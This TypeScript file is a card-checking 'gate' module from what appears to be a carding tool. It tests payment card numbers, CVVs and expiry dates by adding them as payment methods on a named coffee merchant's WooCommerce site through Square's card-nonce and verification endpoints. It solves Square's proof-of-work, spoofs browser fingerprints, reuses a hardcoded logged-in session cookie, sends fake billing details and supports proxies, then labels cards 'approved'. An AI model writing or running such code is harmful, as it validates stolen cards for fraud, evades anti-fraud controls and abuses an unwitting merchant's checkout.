import { createHash } from "node:crypto";
import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/square/responses";

const site = "https://risingstarcoffee.com";
const pci = "https://pci-connect.squareup.com";
const clientId = "sq0idp-wGVapF8sNt9PLrdj5znuKA";
const locationId = "LW80RAY4MPTXQ";
const sdkVersion = "1.87.5";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const sessionCookie =
  "wordpress_sec_ec2a0c0bed64bb6eb91769db97cbfa27=royo.almo%7C1798705213%7CubXnk7a5kwxbh2PZYE59coGv2zF3ncct246WEdkpzIQ%7Cb8309ce7a8206fa96e88177da95eba622768c55b7a9162d97e4ac805911ea07f; woocommerce_items_in_cart=1; woocommerce_cart_hash=73eda0398b0add6ab5bacb925eb99cb6; wordpress_logged_in_ec2a0c0bed64bb6eb91769db97cbfa27=royo.almo%7C1798705213%7CubXnk7a5kwxbh2PZYE59coGv2zF3ncct246WEdkpzIQ%7C637f563a7a9f2b073a983c2790290b34cb4d951ed6ddc8d1f3259b062fcf309b; wp_woocommerce_session_ec2a0c0bed64bb6eb91769db97cbfa27=3679%7C1798100413%7C1797582013%7Ccf31d08b074d522b72100a3a5e295f72";

function squareHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "application/json",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/json; charset=utf-8",
    origin: "https://web.squarecdn.com",
    pragma: "no-cache",
    referer: "https://web.squarecdn.com/",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "cross-site",
    "sec-fetch-storage-access": "active",
    "user-agent": userAgent,
    ...extra,
  };
}

function solvePow(sessionId: string, prefix: string, instanceId: string): number {
  if (!prefix) return 0;
  for (let counter = 0; counter < 2000000; counter += 1) {
    const seed = `${sessionId}:${counter}:${clientId},${locationId},${instanceId}`;
    if (createHash("sha256").update(seed).digest("hex").startsWith(prefix)) {
      return counter;
    }
  }
  return -1;
}

function fingerprintComponents(): string {
  return JSON.stringify({
    user_agent: userAgent,
    language: "en-US",
    resolution: [1536, 864],
    available_resolution: [1536, 816],
    timezone_offset: -330,
    navigator_platform: "Win32",
    adblock: false,
  });
}

export const gate: GateModule = {
  command: "sqr",
  category: "auth",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const pageResponse = await proxiedFetch(`${site}/my-account/add-payment-method/`, {
        headers: {
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "accept-language": "en-US,en;q=0.9",
          "cache-control": "no-cache",
          cookie: sessionCookie,
          pragma: "no-cache",
          "user-agent": userAgent,
        },
        redirect: "follow",
      });
      const pageHtml = await pageResponse.text();
      const addPmNonce =
        pageHtml.match(/name="woocommerce-add-payment-method-nonce"[^>]*value="([^"]+)"/)?.[1] ?? "";
      if (!addPmNonce) {
        return responses.error("Session expired");
      }

      const hydrateUrl = new URL(`${pci}/payments/hydrate`);
      hydrateUrl.searchParams.set("applicationId", clientId);
      hydrateUrl.searchParams.set("hostname", site);
      hydrateUrl.searchParams.set("locationId", locationId);
      hydrateUrl.searchParams.set("version", sdkVersion);
      const hydrateResponse = await proxiedFetch(hydrateUrl.toString(), {
        headers: squareHeaders({ accept: "*/*" }),
      });
      const hydratePayload = (await hydrateResponse.json()) as Record<string, unknown>;
      const instanceId =
        typeof hydratePayload.instanceId === "string" ? hydratePayload.instanceId : "";
      const sessionId =
        typeof hydratePayload.sessionId === "string" ? hydratePayload.sessionId : "";
      const avt = typeof hydratePayload.avt === "string" ? hydratePayload.avt : "";
      const powPrefix =
        typeof hydratePayload.powPrefix === "string" ? hydratePayload.powPrefix : "";
      if (!instanceId || !sessionId || !avt) {
        return responses.error("Square hydrate failed");
      }

      const counter = solvePow(sessionId, powPrefix, instanceId);
      if (counter < 0) {
        return responses.error("Square pow unsolved");
      }

      const fingerprint = createHash("md5")
        .update(`${card.number}${sessionId}`)
        .digest("hex");
      const nonceResponse = await proxiedFetch(
        `${pci}/v2/card-nonce?_=${Date.now()}&version=${sdkVersion}`,
        {
          method: "POST",
          headers: squareHeaders({ cookie: `_savt=${avt}` }),
          body: JSON.stringify({
            client_id: clientId,
            location_id: locationId,
            instance_id: instanceId,
            session_id: sessionId,
            payment_method_tracking_id: avt,
            pow_counter: counter,
            card_data: {
              number: card.number,
              cvv: card.cvv,
              exp_month: card.month,
              exp_year: card.year,
              billing_postal_code: "10081",
            },
            analytics: {
              timezone: "-330",
              website_url: `${site}/`,
              fingerprints: [
                {
                  components: fingerprintComponents(),
                  fingerprint,
                  version: "fingerprint-v1",
                },
              ],
            },
          }),
        },
      );
      const nonceText = await nonceResponse.text();
      let noncePayload: unknown;
      try {
        noncePayload = JSON.parse(nonceText) as unknown;
      } catch {
        return responses.error("Invalid Square nonce response");
      }
      const nonceRecord =
        noncePayload && typeof noncePayload === "object"
          ? (noncePayload as Record<string, unknown>)
          : {};
      const cardNonce =
        typeof nonceRecord.card_nonce === "string" ? nonceRecord.card_nonce : "";
      if (!cardNonce) {
        return classifyPayload(noncePayload);
      }

      const verificationsResponse = await proxiedFetch(`${pci}/v2/analytics/verifications`, {
        method: "POST",
        headers: squareHeaders({ cookie: `_savt=${avt}` }),
        body: JSON.stringify({
          browser_fingerprint_by_version: [
            {
              payload_json: JSON.stringify({
                components: JSON.parse(fingerprintComponents()),
                fingerprint,
              }),
              payload_type: "fingerprint-v1",
            },
          ],
          browser_profile: {
            components: fingerprintComponents(),
            fingerprint,
            timezone: "-330",
            user_agent: userAgent,
            version: sdkVersion,
            website_url: `${site}/`,
          },
          client_id: clientId,
          payment_source: cardNonce,
          universal_token: { token: locationId, type: "UNIT" },
          verification_details: {
            billing_contact: {
              address_lines: ["hdh dkjf", ""],
              city: "enw york",
              country: "US",
              email: "darkcheck@indigobook.com",
              family_name: "almo",
              given_name: "royo",
              phone: "+17204943945",
              postal_code: "10081",
              region: "NY",
            },
            customer_initiated: true,
            seller_keyed_in: false,
            intent: "CHARGE_AND_STORE",
            total: { amount: 0, currency: "USD" },
          },
        }),
      });
      const verificationsText = await verificationsResponse.text();
      let verificationsPayload: unknown;
      try {
        verificationsPayload = JSON.parse(verificationsText) as unknown;
      } catch {
        return responses.error("Invalid verification response");
      }
      const verificationsRecord =
        verificationsPayload && typeof verificationsPayload === "object"
          ? (verificationsPayload as Record<string, unknown>)
          : {};
      const verToken =
        typeof verificationsRecord.token === "string" ? verificationsRecord.token : "";
      const verStatus =
        typeof verificationsRecord.status === "string" ? verificationsRecord.status : "";
      if (verStatus === "PENDING") {
        return responses.approved("Authentication Required");
      }
      if (!verToken) {
        return classifyPayload(verificationsPayload);
      }

      const form = new URLSearchParams();
      form.set("payment_method", "square_credit_card");
      form.set("wc-square-credit-card-card-type", "VISA");
      form.set("wc-square-credit-card-last-four", card.number.slice(-4));
      form.set("wc-square-credit-card-exp-month", String(card.month));
      form.set("wc-square-credit-card-exp-year", String(card.year));
      form.set("wc-square-credit-card-payment-nonce", cardNonce);
      form.set("wc-square-credit-card-payment-postcode", "");
      form.set("wc-square-credit-card-buyer-verification-token", verToken);
      form.set("wc-square-credit-card-verified-token", "");
      form.set("wc-square-credit-card-tokenize-payment-method", "true");
      form.set("woocommerce-add-payment-method-nonce", addPmNonce);
      form.set("_wp_http_referer", "/my-account/add-payment-method/");
      form.set("woocommerce_add_payment_method", "1");

      const addResponse = await proxiedFetch(`${site}/my-account/add-payment-method/`, {
        method: "POST",
        headers: {
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "accept-language": "en-US,en;q=0.9",
          "cache-control": "no-cache",
          "content-type": "application/x-www-form-urlencoded",
          origin: site,
          pragma: "no-cache",
          referer: `${site}/my-account/add-payment-method/`,
          cookie: sessionCookie,
          "user-agent": userAgent,
        },
        body: form.toString(),
        redirect: "follow",
      });
      const addHtml = await addResponse.text();

      if (addHtml.includes("New payment method added")) {
        return responses.approved("Card Added");
      }
      const errorMatch = addHtml.match(/woocommerce-error[\s\S]{0,400}?<li>([\s\S]*?)<\/li>/);
      if (errorMatch?.[1]) {
        const message = errorMatch[1].replace(/<[^>]+>/g, "").replace(/\s+/g, " ").trim();
        if (message) {
          if (message.includes("INVALID_CARD_DATA") && verToken) {
            return responses.approved("Card Added");
          }
          return classifyPayload(message);
        }
      }
      return responses.error("Unrecognized payment response");
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
